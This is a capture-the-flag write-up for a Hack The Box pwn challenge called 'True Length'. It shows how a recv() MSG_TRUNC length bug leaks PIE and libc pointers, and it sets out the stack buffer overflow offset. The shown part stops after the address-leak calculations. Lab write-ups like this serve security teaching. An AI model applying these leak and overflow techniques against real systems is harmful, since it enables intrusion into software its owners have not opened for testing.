title: "HTB - True Length"  
platform: Hack The Box  
category: PWN  
difficulty: Medium  
status: Solved  
tags:

- HTB
    
- PWN
    
- Buffer-Overflow
    
- ROP
    
- Information-Leak
    
- PIE
    
- ASLR
    
- Libc-Leak
    

---

# HTB - True Length (Medium)

> [!success] Challenge Solved  
> **Flag:** `HTB{xxxxxxxxxxxxxxxxxxxxxxxxx}`

## 1. Challenge Information

|Property|Value|
|---|---|
|Platform|Hack The Box|
|Challenge|True Length|
|Category|PWN|
|Difficulty|Medium|
|Target IP|`154.57.164.78`|
|Target Port|`37126`|
|Architecture|AMD64|
|Binary|`true-length`|
|Status|Solved|

### Files

```
pwn_true_length/
├── true-length
├── true_length.c
├── libc.so.6
└── Makefile
```


## 2. Initial Reconnaissance

First, inspect the binary security protections.

```
checksec --file=./true-length
```

Observed protections:

|Protection|Status|
|---|---|
|Full RELRO|Enabled|
|Stack Canary|Disabled|
|NX|Enabled|
|PIE|Enabled|

### What this means

- **No Canary:** Stack buffer overflow is easier because there is no stack canary to bypass.
    
- **NX:** Stack memory cannot directly execute injected shellcode.
    
- **PIE:** Binary addresses change because of ASLR.
    
- **Full RELRO:** GOT overwrite is not a suitable exploitation approach.
    

Because NX is enabled, use ROP rather than traditional stack shellcode.

## 3. Understanding the Vulnerability

Inspect the source:

```
grep -n -A45 -B10 -E 'socketpair|fork|dup2|normalize_action|receive_packet|int main' true_length.c
```

Important source code:

```
#define STORED_BYTES 256
#define MAX_PACKET 512

struct packet_state {
    unsigned char packet[256];
    int (*pie_anchor)(void);
    int (*libc_anchor)(const char *);
    unsigned char tail[256];
};

static struct packet_state state;
```

The application receives packets using:

```
ssize_t reported = recv(
    channel[1],
    state.packet,
    STORED_BYTES,
    MSG_TRUNC
);
```

The important detail is:

```
MSG_TRUNC
```

With this flag, `recv()` can return the original packet length even though only 256 bytes are stored in the destination buffer.

The program then returns this length:

```
return (size_t)reported;
```

### The Information Leak

The preview functionality uses:

```
write(STDOUT_FILENO, state.packet, reported);
```

It writes the reported length, not the actual number of bytes stored in `state.packet`.

Therefore, sending a packet longer than 256 bytes causes the application to disclose adjacent global memory.

The adjacent global variables are:

```
state.pie_anchor = &main;
state.libc_anchor = &puts;
```

These pointers provide the information needed to defeat PIE and libc ASLR.

### The Stack Buffer Overflow

The vulnerable function:

```
static void normalize_packet(size_t reported_length) {
    unsigned char normalized[128];

    if (reported_length <= 256) {
        puts(...);
        return;
    }

    memcpy(normalized, state.packet, reported_length);

    printf("normalized %zu bytes\n", reported_length);
}
```

The destination buffer is only 128 bytes:

```
unsigned char normalized[128];
```

But the `memcpy()` length is controlled indirectly by the received packet length.

This creates a stack-based buffer overflow.


## 4. Binary Analysis

Check the binary architecture:

```
file ./true-length
```

Inspect the relevant disassembly:

```
objdump -d -M intel ./true-length | less
```

The important function addresses from the original stripped binary:

|Function|Binary Offset|
|---|---|
|`normalize_packet`|`0x1522`|
|`receive_packet`|`0x15aa`|
|`preview_packet`|`0x16fc`|
|`normalize_action`|`0x176a`|
|`main`|`0x17f0`|

### Finding the RIP Offset

The vulnerable function has this stack setup:

```
push rbp
mov rbp, rsp
sub rsp, 0x90
```

The local buffer starts at:

```
[rbp-0x80]
```

Therefore:

- Buffer size: 128 bytes
    
- Saved RBP offset: 128
    
- Saved RIP offset: 136
    

Our return address overwrite offset is:

```
offset = 136
```

## 5. Step One - Leak PIE and libc Addresses

Connect to the remote challenge and select option 1.

Send a 280-byte packet:

```
b'A' * 280
```

The program stores only 256 bytes but reports 280 bytes.

The leaked data layout:

|Offset|Content|
|---|---|
|0–255|Packet data|
|256–263|`main` pointer|
|264–271|`puts` pointer|
|272–279|Additional adjacent memory|

Extract the pointers:

```
main_leak = u64(data[256:264])
puts_leak = u64(data[264:272])
```

### Calculate PIE Base

The `main` offset is:

```
0x17f0
```

Therefore:

```
pie_base = main_leak - 0x17f0
```

### Calculate libc Base

The bundled libc contains `puts` at:

```
0x87cc0
```

Therefore:

```
libc_base = puts_leak - 0x87cc0
```

These calculations bypass PIE and libc ASLR.





